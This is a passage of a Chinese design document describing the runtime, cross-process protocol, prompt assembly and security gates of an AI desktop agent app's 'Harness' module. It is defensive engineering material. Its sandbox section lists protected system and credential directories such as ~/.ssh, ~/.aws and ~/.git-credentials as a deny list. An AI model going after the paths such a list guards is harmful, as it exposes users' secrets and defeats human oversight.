# 详设-02｜Harness 运行时与安全交互

> **文档定位**：纯现状源码逆向详细设计（100% 忠实还原当前实现，不含目标态重构或改造方案；已知偏差与缺陷仅以编号外链至架构文档与缺陷分析报告）。
> **分析基准**：`xxl-ai-desk` **`v2.1.1-SNAPSHOT`**（上游基准提交 `14a870dd`；当前分支 `docs/xxl-ai-desk-requirements`，`src/modules/harness/` 与上游 `upstream/master` 逐字节一致）。
> **上位文档**：[XXL-AI-Desk需求分析文档.md](../XXL-AI-Desk需求分析文档.md) · [XXL-AI-Desk架构设计文档.md](../XXL-AI-Desk架构设计文档.md)
> **缺陷与测试台账**：[XXL-AI-Desk-全模块单元测试指南与缺陷分析报告.md](../XXL-AI-Desk-全模块单元测试指南与缺陷分析报告.md)

## 文档变更履历

| 版本 | 日期时间 | 变更类型 | 变更摘要 | 文档提交 | 源码基准 |
|---|---|---|---|---|---|
| `v1.0` | `2026-12-25 11:20` | 新增 | 初版落地：对照需求文档 §3.1 / §3.3 与架构文档 §2.3 / §3.1–3.3 / §4.1–4.2，完成 Harness 九组件运行时、跨进程协议、模型适配与三层安全闸门纯现状源码级详设 | `bd6af08e` | `v2.1.1-SNAPSHOT (14a870dd)` |
| `v1.1` | `2026-12-25 13:15` | 增补 | 新增「六、端到端实操举例」章节（9 段提示词裁剪与 `runtimeFingerprint` 复用/重建对比、三层安全闸门 6 条命令判定实战、双模式 HITL 跨进程报文实录、`length` 续写与 5 次重试状态演进），原第六章顺延为第七章 | `bd6af08e` | `v2.1.1-SNAPSHOT (14a870dd)` |
| `v1.2` | `2026-12-25 14:05` | 修订 | 核校 `harness/` 文件数（60 个去重文件）与关联单测数（24 个并统一 `tests/modules/` 路径前缀），修正 `guardPaths` 优先级序号（`protectedRoots` 为第 ④ 级）、摘要/记忆上限与触发逻辑、API Key Base64 解码表述、RAG 本轮首次注入措辞、`例 4` 与 `DEFECT-H13a` 一致性及 `DEFECT-H15/H16` 精确行号 | 本次修订 | `v2.1.1-SNAPSHOT (14a870dd)` |
| `v1.3` | `2026-12-25 14:40` | 同步 | 同步单测缺陷台账重命名后的交叉链接为 `XXL-AI-Desk-全模块单元测试指南与缺陷分析报告.md` | 本次同步 | `v2.1.1-SNAPSHOT (14a870dd)` |

---

## 一、需求与架构承接对照及 9 组件目录映射

### 1.1 需求与架构承接矩阵

| 上位章节 / 约束 | 本文承接章节 | 核实要点 |
|---|---|---|
| 需求 §3.1 Harness 运行时与权限安全 | §1.2、§3、§4 | 三进程隔离、9 组件收口、`runtimeFingerprint` 指纹、精简内置工具与三层安全闸门 |
| 需求 §3.3(3)–(4) 持久化编排与时序 | §2、§3.1、§4.1 | 主进程 `runTurn` 唯一轮次入口 + Worker `runPrompt` 循环 + `checkpoint` / 3s 草稿协同 |
| 架构 图 1 / 图 2 / 图 3 | §1.2、§1.3 | 端口依赖倒置（`configureHarness`）、Pi 模型适配唯一共享出口 |
| 架构 流 1 / 流 2 / 流 3 | §3.1–§3.3、§4.4–§4.6 | 多模态与 RAG 预检索、`autonomous` 前置拦截、MCP 2s 发现预算与迟到热追加、摘要/记忆触发 |
| 架构不变式 1 / 3 / 4 / 7 / 8 / 9 | 全文 | 零第 10 组件（RAG 走端口预检索）、`guardPath(s)` 唯一闸门、`read_skill` 胶水工具不进目录 |

### 1.2 `src/modules/harness/` 60 文件与 9 组件边界映射

路径前缀均为 `xxl-ai-desk/src/modules/harness/`：

| 切片 / 组件 | 相对文件路径 | 核心职责边界 |
|---|---|---|
| **模块出口与 i18n (3)** | `index.ts`、`i18n/zh.json`、`i18n/en.json` | 对外唯一公共出口与双语领域词条 |
| **Shared 契约 (9)** | `shared/{index,ports,protocol,event,interaction,provider,session,messageStatus}.ts`、`shared/content/history.ts` | 跨进程纯 TS 端口、协议、事件、交互、状态与历史窗口纯算法 |
| **Main 入口 (2)** | `main/index.ts`、`main/wiring.ts` | 主进程出口与 `configureHarness` / `harnessDeps()` 单例依赖容器 |
| **Worker 入口 (4)** | `worker/entry.ts`、`worker/index.ts`、`worker/i18n.ts`、`worker/logger.ts` | `utilityProcess` 消息循环；`worker/index.ts` 仅向 Bot / Translate Worker 暴露 Pi 模型适配 |
| **组件 1：Loop (4)** | `main/loop/turn.ts` (641L)；`worker/loop/{index(399L),message(118L),retry(16L)}.ts` | 唯一轮次编排入口、Pi Agent 循环、5 次重试、长度续写 |
| **组件 2：Content (3+1)** | `main/content/{prompt(142L),serialize(112L)}.ts`、`shared/content/history.ts` (144L，已计入 Shared 契约)；`worker/content/token.ts` (27L) | 9 段系统提示词、序列化归一化、50 条 / 120k 历史裁剪、Token 分项估算 |
| **组件 3：Session (4)** | `main/session/{status(36L),summary(219L)}.ts`；`worker/session/{runtime(86L),summary(43L)}.ts` | 会话状态机落库广播、Agent 缓存与 `activeAgents` 解耦、上限 2000 字摘要触发与生成 |
| **组件 4：Tool (14)** | `worker/tool/{index,toolkit,registry,assemble,fileTerminal,fsRead,fsWrite,shell,shellPolicy,interaction}.ts`、`worker/tool/browser/{tools,browserOperate,browserBridgeClient,browserFormat}.ts` | 工具白名单/权限装配、`raceAbort` + `clipToolResult`、文件/终端/浏览器/询问工具与 Shell 静态策略 |
| **组件 5：Runtime (6)** | `main/runtime/{host(426L),interaction(130L),interactionPolicy(29L)}.ts`；`worker/runtime/{index,sandbox(194L),hitl(103L)}.ts` | Worker 托管与路由、跨进程 HITL 配对、`autonomous` 前置策略、路径沙箱闸门 |
| **组件 6：Model (3)** | `main/model/target.ts` (66L)；`worker/model/{build(147L),invoke(78L)}.ts` | 严格/宽松模型目标解析；跨应用唯一的 Pi Models 适配与一次性补全 |
| **组件 7：Memory (2)** | `main/memory/trigger.ts` (195L)；`worker/memory/generate.ts` (39L) | 项目级长期记忆触发、防重入与上限 2000 字 4 章节生成 |
| **组件 8：Mcp (4)** | `main/mcp/index.ts` (49L)；`worker/mcp/{runtime(58L),convert(162L),naming(35L)}.ts` | MCP 测连/工具列举代理、2s 预算发现与热追加、Pi 工具转换与 64 字符命名归一 |
| **组件 9：Skill (2)** | `main/skill/index.ts` (18L)；`worker/skill/tool.ts` (107L) | 启用技能过滤与 `read_skill` 工具实现（双向 `realpath` 防越界） |

> 知识库检索（RAG）**不新增第 10 个组件**：由 `main/loop/turn.ts` 在 `beginTurn` 后经 `HarnessDataSource.retrieveKnowledge` 预执行，结果经 `RunAgentInput.knowledgeContext` 下发并写入 `toolSource: 'rag'` 合成事件。

### 1.3 组合根装配映射（`src/main/harnessWiring.ts:52-174`）

`configureHarnessRuntime(ipc, getWindow)` 在启动期调用一次，向 `harness/main/wiring.ts` 注入 `HarnessDeps`（未配置时 `harnessDeps()` 直接抛 `Error('Harness dependencies are not configured')`）：

1. **运行期解析器（2 个，L57–L65）**：
   - `setSessionActiveResolver((sessionId) => !isSessionRemoved(sessionId))`（内存拦截已删会话迟到事件/交互）；
   - `setInteractionAutoResolver((sessionId, request) => { const session = getSession(sessionId); return session ? resolveUnattendedInteraction(resolveSessionCollaborationMode(session), request) : null })`。
2. **`HarnessDataSource`（13 方法，L66–L83）**：`getSession`（`toSessionSnapshot`）、`getSessionSummary`、`getAgent`（`toAgentSnapshot`）、`getProject`（投影 `{ id, path }`）、`getProvider`（`toProviderConfig`，`apiKey` 已 Base64 解码）、`getMemoryState`、`listSkills`（`listSkillsForRuntime`）、`listMcpServers`（`listMcpRuntimeConfigs`）、`getSettings`、`getRuntimePath`（`buildRuntimePath`）、`getMcpRuntimePath`（`buildMcpRuntimePath`）、`getSkillsDir`、`retrieveKnowledge`（唯一异步方法）。
3. **`HarnessSessionStore`（16 属性，L87–L108）**：`beginTurn`（`startTurn`）、`replaceTurnMessages`、`appendTurnMessages`、`appendTurnNotice`、`appendTurnToolEvent`、`updateSessionStatus`、`updateSessionTitle`、`saveContextUsage`（`saveSessionContextUsage`）、`getSessionSummary`、`listHistoryMessages`、`listHistoryMessagesAfter`、`countTurnsAfter`、`saveSessionSummary`、`listNewProjectMessages`、`saveMemory`、`isSessionActive`（`!isSessionRemoved(sessionId)`）。
4. **`HarnessEventSink`（3 方法，L109–L119）**：`event`（`CHAT_IPC.event`）、`interactionRequest`（无窗口返回 `false`，否则发 `CHAT_IPC.interactionRequest` 返 `true`）、`interactionCancel`（`CHAT_IPC.interactionCancel`）。

---

## 二、端口接口与跨进程协议完整契约

### 2.1 三大端口接口（`src/modules/harness/shared/ports.ts:29-198`）

```ts
export interface HarnessSessionSnapshot {
  id: number; title: string; projectId: number; agentId: number
  providerId: number; modelId: string; reasoningLevel: ReasoningLevel
  resourcePermission: ResourcePermission
}
export interface HarnessAgentSnapshot {
  id: number; name: string; systemPrompt: string
  skillIds: string[]; mcpIds: number[]; kbIds: number[]; tools: AgentToolSwitches
}
export interface HarnessProjectSnapshot { id: number; path: string }
export interface HarnessSettings {
  language: AppLanguage; memoryEnabled: boolean
  sessionDefaults: { providerId: number; modelId: string }
}
export interface HarnessSummary { summary: string; lastMessageId: number }
export interface HistoryMessage {
  id: number; sessionId: number; messageId: number; role: string
  source: MessageSource | null; content: string; data: string; addTime: string
}
export interface HarnessTurnMessage {
  role: string; content: string; data: string; timestamp?: number; source?: MessageSource | null
}
export interface TurnToolEventInput {
  toolCallId: string; toolName: string; toolSource: ToolSource; toolLabel?: string
  args?: unknown; result?: string; details?: unknown; isError?: boolean; durationMs?: number; stepNo?: number
}
export interface HarnessDeps {
  data: HarnessDataSource     /* 13 个读方法，仅 retrieveKnowledge 为 Promise */
  store: HarnessSessionStore  /* 16 个同步方法 */
  events: HarnessEventSink    /* event / interactionRequest / interactionCancel */
}
```

### 2.2 跨进程协议全集（`src/modules/harness/shared/protocol.ts:25-147`）

```ts
export interface ModelRequestTrace {
  providerId: number; modelId: string; contextWindow: number
  httpStatus: number; request: string; contextBreakdown?: unknown
}
export type PathAction = 'read' | 'write' | 'command'

/* 完整 20 字段（18 必填 + 2 可选） */
export interface RunAgentInput {
  sessionId: number; turnId: number; provider: ProviderModelConfig; modelId: string
  reasoningLevel: ReasoningLevel; systemPrompt: string; messages: unknown[]
  language: 'zh' | 'en'; resourcePermission: ResourcePermission; rootDir: string
  runtimeFingerprint: string; runtimePath: string; mcpRuntimePath: string
  mcpServers: McpRuntimeConfig[]; skills: SkillRuntimeConfig[]; skillsDir: string
  tools: AgentToolSwitches; text: string
  images?: ModelImageContent[]   /* 可选：仅多模态模型下发 */
  knowledgeContext?: string      /* 可选：RAG 命中片段格式化文本 */
}

export interface MemoryGenerateInput {
  requestId: string; sessionId: number; provider: ProviderModelConfig; modelId: string
  language: 'zh' | 'en'; oldMemory: string; transcript: string
}
export interface SessionSummaryGenerateInput {
  requestId: string; sessionId: number; provider: ProviderModelConfig; modelId: string
  language: 'zh' | 'en'; oldSummary: string; transcript: string
}

/* 主进程 -> Worker（11 种） */
export type WorkerRequest =
  | { type: 'run'; input: RunAgentInput }
  | { type: 'abort'; sessionId: number }
  | { type: 'evict'; sessionId: number }
  | { type: 'clear-permissions'; sessionId: number }
  | { type: 'shutdown' }
  | { type: 'interaction-response'; requestId: string; result: InteractionResult }
  | { type: 'mcp-test'; requestId: string; server: McpRuntimeConfig; runtimePath: string; language: 'zh' | 'en' }
  | { type: 'mcp-tools'; requestId: string; server: McpRuntimeConfig; runtimePath: string; language: 'zh' | 'en' }
  | { type: 'memory-generate'; input: MemoryGenerateInput }
  | { type: 'summary-generate'; input: SessionSummaryGenerateInput }
  | { type: 'browser-action-result'; requestId: string; result: BrowserActionResult }

/* Worker -> 主进程（11 种） */
export type WorkerMessage =
  | { type: 'event'; sessionId: number; event: HostEvent }
  | { type: 'browser-action'; requestId: string; sessionId: number; action: BrowserAction }
  | { type: 'run-done'; sessionId: number; messages: unknown[] }
  | { type: 'run-error'; sessionId: number; message: string }
  | { type: 'interaction-request'; requestId: string; sessionId: number; request: InteractionRequest }
  | { type: 'interaction-cancel'; requestId: string }
  | { type: 'mcp-test-result'; requestId: string; result: McpTestResult }
  | { type: 'mcp-tools-result'; requestId: string; tools: McpToolMeta[] }
  | { type: 'memory-result'; requestId: string; ok: boolean; content?: string; message?: string }
  | { type: 'summary-result'; requestId: string; ok: boolean; content?: string; message?: string }
  | { type: 'mcp-result-error'; requestId: string; message: string }
```

### 2.3 事件与人机交互契约（`shared/event.ts`、`shared/interaction.ts`）

- **`ToolSource`**（`event.ts:13`）：`'builtin' | 'mcp' | 'rag'`。
- **`HostEvent`（Worker → Main，10 种，`event.ts:16-26`）**：`delta` · `thinking` · `tool_start` · `tool_end` · `usage` · `checkpoint` · `notice` · `retry` · `done` · `error`。
- **`ChatEvent`（Main → Renderer，12 种，`event.ts:29-38`）**：`{ sessionId: number } & (Exclude<HostEvent, { type: 'checkpoint' }> | ChatLifecycleEvent)`——剔除 `checkpoint`，附加 `sessionId` 与 3 种生命周期事件：`turn-start`、`status`、`aborted`。
- **`InteractionPermission`**（`interaction.ts:13-20`）：`{ tool: string; action: 'write' | 'command'; paths: string[]; root: string; command?: string }`（不含 `'read'`）。
- **`InteractionRequest`**（`interaction.ts:44`）：`QuestionInteractionRequest`（`type: 'question'`）| `ApprovalInteractionRequest`（`type: 'approval'`）。
- **`InteractionResult`**（`interaction.ts:46-51`）：`'answered' | 'allowed'(remember?) | 'declined' | 'autonomous' | 'cancelled'`（5 种终态）。

### 2.4 Provider / Session / MessageStatus 契约

- **`ProviderModelConfig`**（`shared/provider.ts:10-31`）：三类 Worker 唯一共享供应商契约 `{ id, name, baseUrl, apiKey, headers, models, sessionId? }`；`HarnessProviderConfig` 追加 `enabled: boolean`。
- **`shared/session.ts:10-71`**：`SESSION_SUMMARY_MAX_CHARS = 2000`；`SESSION_TRIGGER_TYPES = ['manual','schedule','resume','bot']`；`SESSION_COLLABORATION_MODES = ['ask-user','autonomous']`；`SESSION_RUN_MODES = ['chat','goal']`；`SESSION_STATUSES = ['idle','running','waiting-confirm','completed','failed','aborted']`；`resolveSessionCollaborationMode(session)` 将 `schedule`/`bot` 强归一 `'autonomous'`；`MessageSource = 'runtime:continue'`。
- **`messageStatusOf(message)` 严格 5 级优先级**（`shared/messageStatus.ts:37-50`）：
  1. `role !== 'assistant'` → `''`
  2. `stopReason === 'aborted'` → `'aborted'`
  3. `stopReason === 'error' || errorMessage` → `'error'`
  4. `stopReason === 'length'` → `'truncated'`
  5. 其余：`hasVisiblePart(content)`（含 `text` 或 `toolCall`，纯 `thinking` 不算可见）`? 'success' : 'error'`

---

## 三、核心运行流程与状态机

### 3.1 图 1｜`runTurn` 主进程与 Worker 协同全生命周期时序图

```mermaid
sequenceDiagram
    autonumber
    participant Caller as "Chat / Schedule / Bot"
    participant Turn as "Main: runTurn (turn.ts)"
    participant Host as "Main: host.ts"
    participant W as "Worker: entry.ts / loop"
    participant BG as "Summary & Memory"

    Caller->>Turn: "runTurn(input, observer?)"
    Turn->>Turn: "isTurnRunning 互斥检查 + 清空 abort/discarded"
    Turn->>Turn: "自动标题 + store.beginTurn + turn-start + status=running"
    Turn->>Turn: "resolveRuntimeTarget (严格) + 校验 project/agent + buildAttachmentPrompt"
    opt "agent.kbIds 非空"
        Turn->>Turn: "retrieveTurnKnowledge (toolSource=rag, stepNo=1, 单段截 4000)"
    end
    Turn->>Turn: "buildSystemPrompt (9 段) + listHistoryMessagesAfter + SHA1 runtimeFingerprint (11 字段)"
    Turn->>Host: "await prepareRuntime() -> 复核 discardedSessions / sessionAlive"
    Host->>W: "WorkerRequest: run (RunAgentInput)"
    W->>W: "acquireAgent (命中缓存复用 / 否则重建 + MCP 2s 发现预算)"
    W->>W: "applyRunMessages + runPrompt 循环 (40ms 合批事件回传)"
    W-->>Host: "run-done / run-error (过滤 role !== system)"
    Host-->>Turn: "flushPendingEviction + 返回结果"
    alt "result.interrupted"
        Turn->>Turn: "刷草稿 + persistInterruptedTip + status=failed"
    else "result.ok"
        Turn->>Turn: "终态 replaceTurnMessages + status=completed"
        Turn-)BG: "fire-and-forget: maybeCompressSession & maybeGenerateMemory"
    else "失败 / catch"
        Turn->>Turn: "evictAgent (catch) + fail() -> status=failed"
    end
    Turn->>Turn: "finally: 清 draftTimer; 若 abortRequested 且存活 -> status=aborted + 广播 aborted"
```

### 3.2 图 2｜Worker `runPrompt` 连续失败重试、长度续写与主动中止状态机

```mermaid
stateDiagram-v2
    [*] --> LoopEntry: "start = messages.length, failures = 0"
    LoopEntry --> Aborted: "isSessionAborted(sessionId)"
    LoopEntry --> Invoke: "first=true 拼 knowledgeContext+text+images; 否则 runtime:continue"
    Invoke --> Aborted: "thrown && isSessionAborted / reason==='aborted'"
    Invoke --> Done: "reason === 'stop'"
    Invoke --> ResetAndCheck: "!thrown && reason !== 'error'"
    ResetAndCheck --> ContinueNext: "reason === 'length' (failures=0, 不计失败)"
    Invoke --> FailureHandle: "thrown || reason === 'error' || 未知状态"
    FailureHandle --> ErrorEnd: "failures + 1 >= 5 (appendAssistantNote + 发 error)"
    FailureHandle --> RetryWait: "failures < 5 (发 retry; 若提问未入栈则 reset first=true)"
    RetryWait --> LoopEntry: "sleep(3000ms)"
    ContinueNext --> LoopEntry
    Aborted --> [*]
    Done --> [*]
    ErrorEnd --> [*]
```

### 3.3 图 3｜三层安全闸门与双模式 HITL 判定流程图

```mermaid
flowchart TD
    CMD["工具调用: write / edit / bash / ask_user"] --> IS_ASK{"是否为 ask_user?"}
    IS_ASK -->|"是"| HITL_REQ["hitl.ts: requestInteraction (登记 ia_* Promise + AbortSignal 竞速)"]
    IS_ASK -->|"否 (bash)"| DANG["shellPolicy.detectDangerousCommand (8 条正则)"]
    DANG -->|"命中"| DENY["直接拒绝返回错误"]
    DANG -->|"通过"| EXTRACT["shellPolicy.findOutsideWriteTargets (剥 heredoc / 切段 / 4 类写提取)"]
    EXTRACT --> GUARD["sandbox.guardPaths (pathGuard.canonicalize)"]
    IS_ASK -->|"否 (write/edit)"| GUARD

    GUARD --> ACT{"action === 'read'?"}
    ACT -->|"是"| ALLOW["直接放行"]
    ACT -->|"否"| RO{"resourcePermission === 'read-only'?"}
    RO -->|"是"| DENY
    RO -->|"否"| SK{"命中 trustedRoots (skillsDir)?"}
    SK -->|"是"| ALLOW
    SK -->|"否"| PROT{"命中 protectedRoots (系统/凭据目录)?"}
    PROT -->|"是 (full-access 亦拒)"| DENY
    PROT -->|"否"| SCOPE{"项目根 / tempRoots / full-access / sessionTrusted?"}
    SCOPE -->|"是"| ALLOW
    SCOPE -->|"否"| MERGE["去重收集 pending, 合并为单次 approval"]
    MERGE --> HITL_REQ

    HITL_REQ --> AUTO{"Main openInteraction: autoResolver (autonomous)?"}
    AUTO -->|"approval"| AUTO_DEC["同步返回 declined (不推 UI, 不切 waiting-confirm)"]
    AUTO -->|"question"| AUTO_Q["同步返回 autonomous (不推 UI, 不切 waiting-confirm)"]
    AUTO -->|"ask-user (返回 null)"| WIN{"主窗口存在?"}
    WIN -->|"否"| CANCEL["同步返回 cancelled"]
    WIN -->|"是"| UI["retainPrompt (0->1 切 waiting-confirm) -> 内联卡片"]
    UI --> RESP["用户应答 (remember=true 写 sessionTrusted) 或取消 -> releasePrompt (归 0 回 running)"]
```

---

## 四、核心组件与关键算法拆解

### 4.1 主进程编排 `runTurn` 与终止出口（`src/modules/harness/main/loop/turn.ts`）

- **模块状态**：`DRAFT_PERSIST_INTERVAL = 3000`（L40）、`abortRequested = new Set<number>()`（L43）、`discardedSessions = new Set<number>()`（L45）。
- **主流程（L238–L613）**：
  1. 互斥检查 `isTurnRunning(sessionId)`，运行中仅下发 `runtime.sessionBusy` 错误并 return；清理遗留 `abortRequested` / `discardedSessions`。
  2. 装配 `draftParts` / `persistRound`（L310）/ `scheduleDraftPersist`（L324）/ `persistCheckpoint` / `emitEvent` / `fail`（L389–L402）。其中 `emitEvent` 拦截 `checkpoint` 不下发渲染层；遇 `error && abortRequested` 转为 `done`；遇 `error && contextReady` 调 `describeError` 附加供应商与模型名（详见 `DEFECT-H15`）。
  3. 自动标题、即时落库 `turnId = store.beginTurn(...)`（L420）、`turn-start` + `status='running'`、严格校验 `resolveRuntimeTarget`（L431）、校验 `project` / `agent`、`buildAttachmentPrompt`（L451）。
  4. 若 `agent.kbIds.length > 0`，调用 `retrieveTurnKnowledge`（L102–L165，调用点 L461）：先发 `tool_start('search_knowledge', toolSource: 'rag')`，单段正文截 `KNOWLEDGE_HIT_TEXT_MAX = 4000`，逐条发 `degraded` `notice`，写入 `stepNo: 1` 工具事件并回发 `tool_end`。
  5. `buildSystemPrompt`（L474）、`historyAfterId = Math.max(summary.lastMessageId, turnId)`（L486，现状详见 `DEFECT-H14`）、SHA-1 `runtimeFingerprint`（L494–L511）。
  6. `await prepareRuntime()`（L545）后复核 `discardedSessions` / `sessionAlive`；调用 `await runTurnRuntime(runInput, emitEvent)`（L553）；成功分支终态 `replaceTurnMessages`（L579）并异步 fire-and-forget 触发 `maybeCompressSession`（L587）与 `maybeGenerateMemory`（L591）。
  7. `catch`（L594）执行 `evictAgent` + `fail`；`finally`（L599–L613）清定时器，若 `abortRequested && sessionAlive` 置 `'aborted'` 并广播 `aborted`（现状瞬态抖动见 `ARCH-02` / `DEFECT-H16`）。
- **终止出口**：`abortTurn`（L616）、`discardSessionTurn`（L624）、`onSessionRuntimeDiscard`（L636：依次 `discardSessionTurn` → `abortTurn` → `evictAgent` → `clearSessionPermissions`）。

### 4.2 提示词装配、序列化与历史窗口

- **`SystemPromptSources` 8 字段**（`main/content/prompt.ts:17-34`）：`language`、`agentInstruction`、`memory`、`summary`、`skills`、`mcpServers`、`resourcePermission`、`tools`。
- **`hasTools`**（L81–L87）：`Object.values(sources.tools).some(Boolean) || sources.skills.length > 0 || sources.mcpServers.length > 0`。
- **9 段固定顺序 `PROMPT_SECTIONS`**（L121–L131）：
  1. `instructionSection`（去首尾空白，空省略）
  2. `memorySection`（非空注入 `harness.memoryInject`）
  3. `summarySection`（非空注入 `harness.summaryInject`）
  4. `skillSection`（`skills.length > 0` 渲染索引与不得覆盖系统安全规则声明）
  5. `mcpSection`（`mcpServers.length > 0` 渲染服务名列表）
  6. `resourcePermissionSection`（`!hasTools` 省略；否则按三档注入权限指引）
  7. `toolUsageSection`（仅 `hasTools` 下发）
  8. `fileDeliverySection`（仅 `hasTools` 下发）
  9. `interactionSection`（仅 `sources.tools.interaction === true` 下发）
  内置工具清单 `builtin.guide` 不在此处，由 Worker `createAgent` 拼接于末尾（`worker/loop/index.ts:100`）。
- **`main/content/serialize.ts`（112 行）**：`contentToText`（仅 `text` 块）、`normalizeHistoryMessage`（删 `requestTrace`，滤 `system`/非数组 `content`）、`messageDisplayTime`（`timestamp + durationMs`）、`serializeRuntimeMessages`（`skipPrompt` 跳首条 `user`，剥离 `source` 为独立列）、`historyEntriesOf`（解析失败返 `null`）、`buildHistory`。
- **`shared/content/history.ts`（上游 `v2.1.1-SNAPSHOT` 现状 144 行）**：
  - 常量：`HISTORY_MAX_MESSAGES = 50`（L15），`HISTORY_MAX_CHARS = 120_000`（L18）。
  - `isTurnStart`（L40–L42）：`role === 'user' && !isRuntimeSource(source)`。
  - `stripThinking`（L49–L75）：剔除 `thinking` 块；纯 `thinking` 消息转为 `runtime.abortNote`（若 `aborted`）或 `stopReason='error'` + `runtime.thinkingOnlyNote`。
  - `stripUnpairedToolCalls`（L81–L107）：收集 `toolResult.toolCallId` 剔除悬空 `toolCall`，全空则丢弃整条。
  - `historySize`（L110–L117）：`JSON.stringify` replacer 对 `type === 'image'` 的 `data` 返 `''`。
  - `trimHistory`（L120–L144）：依次 `stripUnpairedToolCalls` → `stripThinking` → `filter(null)` → `slice(-50)`（仅 `!keepAll`）→ 向后对齐 `isTurnStart` → 循环按轮次裁剪至 `<= 120_000`（仅 `!keepAll`）。*（注：上游现状无前置 `null` 过滤与后置孤立 `toolResult` 清理，见文末 `DEFECT-H06a/b`。）*

### 4.3 模型解析、适配与 Token 估算

- **`main/model/target.ts`（66 行）**：
  - 严格模式 `resolveRuntimeTarget`（L19–L44）：依次校验供应商存在、启用、`modelId` 非空、模型存在、`isSessionModel`（仅 `chat` 类型），绝不静默回退。
  - 宽松模式 `resolveFallbackTarget`（L47–L66）：用于摘要/记忆；供应商缺失或停用返 `null`；按 `session.modelId → settings.sessionDefaults.modelId → 首个 chat 模型` 回退。
- **`worker/model/build.ts`（147 行）**：
  - 常量：`SESSION_PLACEHOLDER = '{session}'`、`DEFAULT_REQUEST_TIMEOUT_MS = 120_000`、`USER_AGENT = 'XXL-AI-Desk'`、`CONTEXT_WINDOW_DEFAULT = 1_000_000`。
  - `withDefaultTimeout` 包装 `openAICompletionsApi()` 默认 120s 超时；`buildRequestHeaders` 替换 `{session}`（无 `sessionId` 跳过整条 Header）并覆写 `User-Agent`。
  - `normalizeBaseUrl`（`common/shared/providerUrl.ts:13-27`）：去单个尾 `/`、空路径补 `/v1`（现状边界见 `DEFECT-M01`）。
  - `isLocalBaseUrl`（L61–L78）：匹配本地/内网主机且 `apiKey` 为空时补 `'not-required'`（IPv6 现状见 `DEFECT-H09`）。
  - 统一 `api: 'openai-completions'`、`reasoning` 开启时附 `thinkingLevelMap: { off: null }`、`input: multimodal ? ['text', 'image'] : ['text']`、`maxTokens: 0`。
- **`worker/model/invoke.ts`（78 行）**：`resolveModel`、`completeText`（摘要与记忆均传 `temperature: 0.2, maxTokens: 3000, timeoutMs: 120_000`）。
- **`worker/content/token.ts`（27 行）**：CJK `/[\u3400-\u9fff\uf900-\ufaff]/g` 计 1 token/字，其余 4 字符/token，`Math.ceil(cjk + (len - cjk) / 4)`；`messageTokens = Math.max(0, used - systemTokens - toolTokens)`。

### 4.4 Worker 托管、Agent 缓存、`runtimeFingerprint` 与 MCP 热追加

- **`main/runtime/host.ts`（426 行）**：
  - `ensureWorker`（L83）：懒启动单实例 `utilityProcess.fork('harness/worker/entry.js')`，传 `XXL_AI_RUNTIME_LOG_DIR`；无周期心跳，依 `exit` 自动清引用并结算所有挂起 `pendingRuns` / `pendingRequests`、调 `clearInteractions()`。
  - `pendingRuns` 保证同会话单轮互斥（L237）；`pendingEvictions` 将运行中 `evictAgent`（L270）延迟至 `run-done`/`run-error` 后补发；`requestWorker`（L310）以 `req_*` 配对并挂超时（MCP `360_000ms`、摘要/记忆 `180_000ms`）。
  - `browser-action` 桥接转发至 `@modules/toolPanel/browser/main#requestBrowserAction`（现状边界见 `DEFECT-H17b`）。
  - `disposeRuntime(timeout = 6000)`（L333）：置 `disposing = true` → 快照后代 PID（POSIX `collectDescendantPids` L369）→ 发 `shutdown` → 超时 Windows `taskkill /T /F`、POSIX 逆序杀进程组 `SIGKILL`（`killPids` L402）→ `alivePids`（L417）兜底。
- **`worker/entry.ts`（339 行）**：`COALESCE_MS = 40` ms 合批 `delta`/`thinking`（遇非增量事件先 `flushDelta`）；`handleRun`（L111–L184）执行并过滤 `role !== 'system'`；`shutdown` 先 `cancelAllInteractions()` 再 `closeAllMcpClients()`。
- **`worker/session/runtime.ts`（86 行）**：维护 `runtimes`（缓存 `Promise<Agent>`，失败驱逐现状见 `DEFECT-H12`）、`activeAgents`（与缓存解耦确保运行中仍可 `abort`）、`abortedSessions`（覆盖创建期间终止）。
- **`runtimeFingerprint`（11 字段 SHA-1，`main/loop/turn.ts:494-511`）**：`provider`、`modelId`、`reasoningLevel`、`systemPrompt`、`resourcePermission`、`rootDir`、`mcpServers`、`skills`、`skillsDir`、`tools`、`language`（不含 `knowledgeContext` / `messages` / `runtimePath` / `mcpRuntimePath`）。
- **MCP 2s 发现预算与迟到热追加**（`worker/mcp/runtime.ts:14-58`、`worker/loop/index.ts:147-153`）：`MCP_DISCOVERY_BUDGET = 2000` ms（单 stdio 连接超时 `300_000ms`）；2s 未就绪返回 `{ tools: [], late: task }` 不阻塞首字，完成后热替换 `agent.state.tools = [...builtin.tools, ...lateTools]` 并更新 `mcpToolNames`。

### 4.5 摘要与长期记忆异步触发

- **会话摘要**（`main/session/summary.ts:18-219`）：`SUMMARY_CONTEXT_RATIO = 0.8`、`SUMMARY_TURN_LIMIT = 20`、`TRANSCRIPT_MAX_CHARS = 60_000`、`TOOL_TEXT_MAX_CHARS = 400`、`SESSION_SUMMARY_MAX_CHARS = 2000`（上限 2000 字符）；`compressingSessions` 按 `sessionId` 互斥；无摘要 **OR** 增量轮次 `>= 20` **OR** `used / window >= 0.8` 触发；含截断至 400 字符的 `tool_call / tool_result`（排除 `thinking` 与运行时注入消息）；落库前校验 `isSessionActive`；失败保留旧摘要与游标。
- **长期记忆**（`main/memory/trigger.ts:24-195`）：`MEMORY_REFRESH_MS = 300_000` ms（5 分钟）、`MEMORY_MAX_CHARS = 2000`（上限 2000 字符）、`TRANSCRIPT_MAX_CHARS = 60_000`；`generatingProjects` 按 `project.id` 互斥；`memoryEnabled` 开启、**游标后存在新消息**，且满足（记忆为空 **OR** 距上次生成 > 5 分钟）时触发；仅收录正常 `user`/`assistant`（排除 `isRuntimeSource`、`error`/`aborted`、工具）；失败保留旧记忆（现状边界见 `DEFECT-H18`）。

### 4.6 安全三层闸门与人机交互

1. **第一层 `pathGuard.ts`**（`common/main/utils/pathGuard.ts:1-53`）：`canonicalize` 对未创建尾部回溯至最近已存在祖先执行 `realpathSync.native` 后拼回；`isWithinRoot` 双侧归一后判 `targetPath === rootPath || targetPath.startsWith(rootPath + sep)`（现状边界见 `DEFECT-H04a/b`）；`assertInside`、`resolveTarget`。
2. **第二层 `sandbox.ts`**（`worker/runtime/sandbox.ts:1-194`）：
   - `protectedRoots()`（L38–L54）：Windows（`SystemRoot`/`ProgramFiles`/`ProgramData`）、POSIX（`/etc /usr /bin /sbin /boot /System /Library`）、全平台凭据（`~/.ssh ~/.aws ~/.gnupg ~/.kube ~/.netrc ~/.git-credentials`）。
